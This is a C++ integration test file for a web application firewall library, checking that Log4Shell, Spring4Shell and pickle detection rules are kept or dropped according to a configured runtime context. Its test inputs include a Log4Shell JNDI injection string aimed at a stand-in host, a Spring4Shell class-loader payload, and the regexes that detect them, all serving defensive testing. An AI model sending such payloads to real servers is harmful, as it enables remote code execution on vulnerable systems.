// Unless explicitly stated otherwise all files in this repository are
// dual-licensed under the Apache-2.0 License or BSD-3-Clause License.
//
// This product includes software developed at Datadog (https://www.datadoghq.com/).
// Copyright 2025 Datadog, Inc.

#include <set>
#include <string>
#include <string_view>

#include "common/gtest_utils.hpp"
#include "configuration/common/common.hpp"
#include "configuration/common/raw_configuration.hpp"
#include "ddwaf.h"

using namespace ddwaf;
using namespace std::literals;

namespace {

constexpr std::string_view base_dir = "integration/static_context/";

constexpr std::string_view log4j_hook =
    "$hook[org.apache.logging.log4j.core.lookup.JndiLookup.lookup, arg2]";
constexpr std::string_view spring_hook =
    "$hook[org.springframework.beans.BeanWrapperImpl.setPropertyValue, arg0]";
constexpr std::string_view python_hook = "$hook[python.pickle.loads, arg0]";

std::set<std::string> known_addresses(ddwaf_handle handle)
{
    uint32_t size = 0;
    const char *const *addresses = ddwaf_known_addresses(handle, &size);
    std::set<std::string> result;
    for (uint32_t i = 0; i < size; ++i) { result.emplace(addresses[i]); }
    return result;
}

bool has_context_address(const std::set<std::string> &addresses)
{
    for (const auto &addr : addresses) {
        if (addr.starts_with("context.")) {
            return true;
        }
    }
    return false;
}

void add_config(ddwaf_builder builder, std::string_view path, const std::string &yaml)
{
    auto *alloc = ddwaf_get_default_allocator();
    auto config = yaml_to_object<ddwaf_object>(yaml);
    ASSERT_NE(config.type, DDWAF_OBJ_INVALID);
    ASSERT_TRUE(
        ddwaf_builder_add_or_update_config(builder, path.data(), path.size(), &config, nullptr));
    ddwaf_object_destroy(&config, alloc);
}

void add_rules(ddwaf_builder builder)
{
    auto *alloc = ddwaf_get_default_allocator();
    auto config = read_file<ddwaf_object>("rules.yaml", base_dir);
    ASSERT_NE(config.type, DDWAF_OBJ_INVALID);
    ASSERT_TRUE(ddwaf_builder_add_or_update_config(builder, LSTRARG("rules"), &config, nullptr));
    ddwaf_object_destroy(&config, alloc);
}

constexpr auto java_vulnerable_context = R"({context: {language: java, language_version: 17.0.9,
    dependencies: {'org.apache.logging.log4j:log4j-core': 2.14.1,
                   'org.springframework:spring-beans': 5.3.17}}})";

// Evaluates a single address/value pair on a new context, returns the result
// code and, if not null, the result object.
DDWAF_RET_CODE eval_one(ddwaf_handle handle, std::string_view address, std::string_view value,
    ddwaf_object *result = nullptr)
{
    auto *alloc = ddwaf_get_default_allocator();
    ddwaf_context context = ddwaf_context_init(handle, alloc);

    ddwaf_object root;
    ddwaf_object_set_map(&root, 1, alloc);
    ddwaf_object_set_string(ddwaf_object_insert_key(&root, address.data(), address.size(), alloc),
        value.data(), value.size(), alloc);

    auto code = ddwaf_context_eval(context, &root, alloc, result, LONG_TIME);
    ddwaf_context_destroy(context);
    return code;
}

TEST(TestStaticContextIntegration, MatchingContextKeepsRules)
{
    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);
    add_rules(builder);
    add_config(builder, "context", java_vulnerable_context);

    ddwaf_handle handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(handle, nullptr);

    auto addresses = known_addresses(handle);
    // log4shell, spring4shell, no-jackson and generic are kept, python-only is dropped
    EXPECT_EQ(addresses, (std::set<std::string>{std::string{log4j_hook}, std::string{spring_hook},
                             "server.request.query", "server.request.body"}));
    EXPECT_FALSE(has_context_address(addresses));

    ddwaf_destroy(handle);
    ddwaf_builder_destroy(builder);
}

TEST(TestStaticContextIntegration, HookAddressEvaluation)
{
    auto *alloc = ddwaf_get_default_allocator();

    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);
    add_rules(builder);
    add_config(builder, "context", java_vulnerable_context);

    ddwaf_handle handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(handle, nullptr);

    // The surviving spring4shell rule matches on its hook address alone, the
    // context conditions have been resolved at build time.
    {
        ddwaf_object result;
        EXPECT_EQ(eval_one(handle, spring_hook, "class.module.classLoader.resources", &result),
            DDWAF_MATCH);
        EXPECT_EVENTS(result, {.id = "spring4shell",
                                  .name = "Spring4Shell class loader manipulation",
                                  .tags = {{"type", "rasp"}, {"category", "vulnerability_trigger"}},
                                  .matches = {{.op = "match_regex",
                                      .op_value = "^class\\.module\\.classLoader",
                                      .highlight = "class.module.classLoader"sv,
                                      .args = {{
                                          .value = "class.module.classLoader.resources"sv,
                                          .address = std::string{spring_hook},
                                      }}}}});
        ddwaf_object_destroy(&result, alloc);
    }

    // The surviving log4shell rule only keeps its two request-time conditions
    // and produces its blocking action.
    {
        ddwaf_context context = ddwaf_context_init(handle, alloc);

        ddwaf_object root;
        ddwaf_object_set_map(&root, 2, alloc);
        ddwaf_object_set_string(
            ddwaf_object_insert_key(&root, log4j_hook.data(), log4j_hook.size(), alloc),
            STRL("ldap://evil.example/a"), alloc);
        ddwaf_object_set_string(ddwaf_object_insert_key(&root, STRL("server.request.query"), alloc),
            STRL("${jndi:ldap://evil.example/a}"), alloc);

        ddwaf_object result;
        EXPECT_EQ(ddwaf_context_eval(context, &root, alloc, &result, LONG_TIME), DDWAF_MATCH);
        EXPECT_EVENTS(result, {.id = "log4shell",
                                  .name = "Log4Shell JNDI lookup",
                                  .block_id = "*",
                                  .tags = {{"type", "rasp"}, {"category", "vulnerability_trigger"}},
                                  .actions = {"block"},
                                  .matches = {{.op = "match_regex",
                                                  .op_value = "^(?:ldap|rmi|dns)://",
                                                  .highlight = "ldap://"sv,
                                                  .args = {{
                                                      .value = "ldap://evil.example/a"sv,
                                                      .address = std::string{log4j_hook},
                                                  }}},
                                      {.op = "match_regex",
                                          .op_value = "jndi",
                                          .highlight = "jndi"sv,
                                          .args = {{
                                              .value = "${jndi:ldap://evil.example/a}"sv,
                                              .address = "server.request.query",
                                          }}}}});
        EXPECT_ACTIONS(
            result, {{"block_request", {{"status_code", 403ULL}, {"grpc_status_code", 10ULL},
                                           {"type", "auto"}, {"security_response_id", "*"}}}});
        ddwaf_object_destroy(&result, alloc);
        ddwaf_context_destroy(context);
    }

    // One request-time condition alone isn't enough
    EXPECT_EQ(eval_one(handle, log4j_hook, "ldap://evil.example/a"), DDWAF_OK);

    // The dropped python rule never matches
    EXPECT_EQ(eval_one(handle, python_hook, "anything"), DDWAF_OK);

    // Providing context addresses at request time has no effect
    EXPECT_EQ(eval_one(handle, "context.language", "python"), DDWAF_OK);

    ddwaf_destroy(handle);
    ddwaf_builder_destroy(builder);
}

TEST(TestStaticContextIntegration, NonMatchingContextDropsRules)
{
    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);
    add_rules(builder);

    // Fixed log4j version (match_regex fails), spring-beans different (equals
    // fails), jackson present (!exists fails)
    add_config(builder, "context", R"({context: {language: java, language_version: 21.0.1,
        dependencies: {'org.apache.logging.log4j:log4j-core': 2.17.1,
                       'org.springframework:spring-beans': 5.3.18,
                       'com.fasterxml.jackson.core:jackson-databind': 2.15.0}}})");

    ddwaf_handle handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(handle, nullptr);

    // server.request.query is shared between log4shell (dropped) and generic
    // (kept), so it remains
    auto addresses = known_addresses(handle);
    EXPECT_EQ(addresses, (std::set<std::string>{"server.request.query"}));

    EXPECT_EQ(eval_one(handle, spring_hook, "class.module.classLoader.resources"), DDWAF_OK);
    EXPECT_EQ(eval_one(handle, "server.request.query", "generic"), DDWAF_MATCH);

    ddwaf_destroy(handle);
    ddwaf_builder_destroy(builder);
}

TEST(TestStaticContextIntegration, OtherLanguageDropsRules)
{
    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);
    add_rules(builder);
    add_config(builder, "context", R"({context: {language: python, language_version: 3.12.1}})");

    ddwaf_handle handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(handle, nullptr);

    // log4shell and spring4shell dropped (language), no-jackson dropped since
    // no dependencies were provided at all, python-only kept
    auto addresses = known_addresses(handle);
    EXPECT_EQ(addresses, (std::set<std::string>{std::string{python_hook}, "server.request.query"}));

    EXPECT_EQ(eval_one(handle, python_hook, "anything"), DDWAF_MATCH);

    ddwaf_destroy(handle);
    ddwaf_builder_destroy(builder);
}

TEST(TestStaticContextIntegration, MissingDependencyDropsRule)
{
    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);
    add_rules(builder);
    add_config(builder, "context",
        R"({context: {language: java, dependencies: {'org.springframework:spring-beans': 5.3.17}}})");

    ddwaf_handle handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(handle, nullptr);

    // log4j-core missing: log4shell dropped; jackson missing: no-jackson kept
    auto addresses = known_addresses(handle);
    EXPECT_EQ(addresses, (std::set<std::string>{std::string{spring_hook}, "server.request.query",
                             "server.request.body"}));

    EXPECT_EQ(eval_one(handle, "server.request.body", "nojackson"), DDWAF_MATCH);

    ddwaf_destroy(handle);
    ddwaf_builder_destroy(builder);
}

TEST(TestStaticContextIntegration, NoContextDropsContextRules)
{
    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);
    add_rules(builder);

    ddwaf_handle handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(handle, nullptr);

    auto addresses = known_addresses(handle);
    EXPECT_EQ(addresses, (std::set<std::string>{"server.request.query"}));

    ddwaf_destroy(handle);
    ddwaf_builder_destroy(builder);
}

TEST(TestStaticContextIntegration, NoRuleSurvivesContext)
{
    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);
    add_config(builder, "rules", R"({version: '2.1', rules: [{id: r1, name: r1,
        tags: {type: rasp, category: c},
        conditions: [{operator: match_regex, parameters: {inputs: [{address: context.language}], regex: ^go$}},
                     {operator: match_regex, parameters: {inputs: [{address: '$hook[x]'}], regex: .*}}]}]})");

    // No rule left: the instance can't be built, as with any empty ruleset
    ddwaf_handle handle = ddwaf_builder_build_instance(builder);
    EXPECT_EQ(handle, nullptr);

    add_config(builder, "context", R"({context: {language: go}})");
    handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(handle, nullptr);
    EXPECT_EQ(known_addresses(handle), (std::set<std::string>{"$hook[x]"}));

    ddwaf_destroy(handle);
    ddwaf_builder_destroy(builder);
}

TEST(TestStaticContextIntegration, ContextUpdateAndRemoval)
{
    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);
    add_rules(builder);
    add_config(builder, "context", java_vulnerable_context);

    ddwaf_handle java_handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(java_handle, nullptr);

    // Update the context on the same path
    add_config(builder, "context", R"({context: {language: python}})");
    ddwaf_handle python_handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(python_handle, nullptr);

    EXPECT_EQ(known_addresses(python_handle),
        (std::set<std::string>{std::string{python_hook}, "server.request.query"}));
    EXPECT_EQ(eval_one(python_handle, python_hook, "anything"), DDWAF_MATCH);
    EXPECT_EQ(eval_one(python_handle, spring_hook, "class.module.classLoader"), DDWAF_OK);

    // The previous instance is unaffected
    EXPECT_EQ(known_addresses(java_handle),
        (std::set<std::string>{std::string{log4j_hook}, std::string{spring_hook},
            "server.request.query", "server.request.body"}));
    EXPECT_EQ(eval_one(java_handle, spring_hook, "class.module.classLoader"), DDWAF_MATCH);
    EXPECT_EQ(eval_one(java_handle, python_hook, "anything"), DDWAF_OK);

    // Removing the context behaves as if none was provided
    ASSERT_TRUE(ddwaf_builder_remove_config(builder, LSTRARG("context")));
    ddwaf_handle no_context_handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(no_context_handle, nullptr);
    EXPECT_EQ(known_addresses(no_context_handle), (std::set<std::string>{"server.request.query"}));

    // And a context can be provided again afterwards, with the same rules
    add_config(builder, "context", java_vulnerable_context);
    ddwaf_handle java_handle2 = ddwaf_builder_build_instance(builder);
    ASSERT_NE(java_handle2, nullptr);
    EXPECT_EQ(known_addresses(java_handle2), known_addresses(java_handle));

    ddwaf_destroy(java_handle);
    ddwaf_destroy(python_handle);
    ddwaf_destroy(no_context_handle);
    ddwaf_destroy(java_handle2);
    ddwaf_builder_destroy(builder);
}

TEST(TestStaticContextIntegration, ContextAlongsideRulesInSameConfig)
{
    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);
    add_config(builder, "all", R"({version: '2.1', context: {language: java},
        rules: [{id: r1, name: r1, tags: {type: rasp, category: c},
        conditions: [{operator: equals, parameters: {inputs: [{address: context.language}], type: string, value: java}},
                     {operator: match_regex, parameters: {inputs: [{address: '$hook[x]'}], regex: .*}}]}],
        custom_rules: [{id: c1, name: c1, tags: {type: rasp, category: c},
        conditions: [{operator: equals, parameters: {inputs: [{address: context.language}], type: string, value: python}},
                     {operator: match_regex, parameters: {inputs: [{address: '$hook[y]'}], regex: .*}}]}]})");

    ddwaf_handle handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(handle, nullptr);
    // The custom rule is subject to the context as well
    EXPECT_EQ(known_addresses(handle), (std::set<std::string>{"$hook[x]"}));

    ddwaf_destroy(handle);
    ddwaf_builder_destroy(builder);
}

TEST(TestStaticContextIntegration, Diagnostics)
{
    auto *alloc = ddwaf_get_default_allocator();
    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);

    {
        auto config = yaml_to_object<ddwaf_object>(
            R"({context: {language: java, language_version: [17], dependencies: {a: 1.0, b: [x]}, runtime: jvm}})");
        ddwaf_object diagnostics;
        EXPECT_TRUE(
            ddwaf_builder_add_or_update_config(builder, LSTRARG("context"), &config, &diagnostics));
        ddwaf_object_destroy(&config, alloc);

        EXPECT_TRUE(ValidateDiagnosticsSchema(diagnostics));
        raw_configuration root(reinterpret_cast<const ddwaf::detail::object &>(diagnostics));
        auto root_map = static_cast<raw_configuration::map>(root);
        auto context = at<raw_configuration::map>(root_map, "context");

        auto loaded = at<raw_configuration::string_set>(context, "loaded");
        EXPECT_EQ(loaded, (raw_configuration::string_set{"language"}));

        auto failed = at<raw_configuration::string_set>(context, "failed");
        EXPECT_EQ(
            failed, (raw_configuration::string_set{"language_version", "dependencies", "runtime"}));

        auto errors = at<raw_configuration::map>(context, "errors");
        EXPECT_EQ(errors.size(), 2);
        EXPECT_TRUE(errors.contains("unknown context key"));
        // language_version: [17] and dependencies.b: [x]
        EXPECT_TRUE(errors.contains("bad cast, expected 'string', obtained 'array'"));

        ddwaf_object_destroy(&diagnostics, alloc);
    }

    // A second context on another path is rejected
    {
        auto config = yaml_to_object<ddwaf_object>(R"({context: {language: python}})");
        ddwaf_object diagnostics;
        EXPECT_FALSE(
            ddwaf_builder_add_or_update_config(builder, LSTRARG("other"), &config, &diagnostics));
        ddwaf_object_destroy(&config, alloc);

        raw_configuration root(reinterpret_cast<const ddwaf::detail::object &>(diagnostics));
        auto root_map = static_cast<raw_configuration::map>(root);
        auto context = at<raw_configuration::map>(root_map, "context");
        EXPECT_STR(at<std::string>(context, "error"), "duplicate context configuration");

        ddwaf_object_destroy(&diagnostics, alloc);
    }

    // The first context (language: java) is still the active one
    add_config(builder, "rules", R"({version: '2.1', rules: [{id: r1, name: r1,
        tags: {type: rasp, category: c},
        conditions: [{operator: match_regex, parameters: {inputs: [{address: context.language}], regex: ^java$}},
                     {operator: match_regex, parameters: {inputs: [{address: '$hook[x]'}], regex: .*}}]}]})");
    ddwaf_handle handle = ddwaf_builder_build_instance(builder);
    ASSERT_NE(handle, nullptr);
    EXPECT_EQ(known_addresses(handle), (std::set<std::string>{"$hook[x]"}));
    ddwaf_destroy(handle);

    ddwaf_builder_destroy(builder);
}

TEST(TestStaticContextIntegration, InvalidContextRules)
{
    auto *alloc = ddwaf_get_default_allocator();
    ddwaf_builder builder = ddwaf_builder_init();
    ASSERT_NE(builder, nullptr);

    auto config = yaml_to_object<ddwaf_object>(R"({version: '2.1', rules: [
        {id: mixed-inputs, name: r, tags: {type: rasp, category: c},
         conditions: [{operator: match_regex, parameters: {inputs: [{address: context.language}, {address: '$hook[x]'}], regex: .*}}]},
        {id: context-only, name: r, tags: {type: rasp, category: c},
         conditions: [{operator: match_regex, parameters: {inputs: [{address: context.language}], regex: .*}}]},
        {id: context-attribute, name: r, tags: {type: rasp, category: c},
         conditions: [{operator: match_regex, parameters: {inputs: [{address: '$hook[x]'}], regex: .*}}],
         output: {attributes: {lang: {address: context.language}}}},
        {id: valid, name: r, tags: {type: rasp, category: c},
         conditions: [{operator: match_regex, parameters: {inputs: [{address: context.language}], regex: .*}},
                      {operator: match_regex, parameters: {inputs: [{address: '$hook[x]'}], regex: .*}}]}]})");

    ddwaf_object diagnostics;
    EXPECT_TRUE(
        ddwaf_builder_add_or_update_config(builder, LSTRARG("rules"), &config, &diagnostics));
    ddwaf_object_destroy(&config, alloc);

    raw_configuration root(reinterpret_cast<const ddwaf::detail::object &>(diagnostics));
    auto root_map = static_cast<raw_configuration::map>(root);
    auto rules = at<raw_configuration::map>(root_map, "rules");

    EXPECT_EQ(at<raw_configuration::string_set>(rules, "loaded"),
        (raw_configuration::string_set{"valid"}));
    EXPECT_EQ(at<raw_configuration::string_set>(rules, "failed"),
        (raw_configuration::string_set{"mixed-inputs", "context-only", "context-attribute"}));

    auto errors = at<raw_configuration::map>(rules, "errors");
    EXPECT_EQ(errors.size(), 3);
    EXPECT_TRUE(errors.contains("condition inputs can't mix context and non-context addresses"));
    EXPECT_TRUE(errors.contains("rule has no conditions on non-context addresses"));
    EXPECT_TRUE(errors.contains("attributes can't target context addresses"));

    ddwaf_object_destroy(&diagnostics, alloc);
    ddwaf_builder_destroy(builder);
}

} // namespace
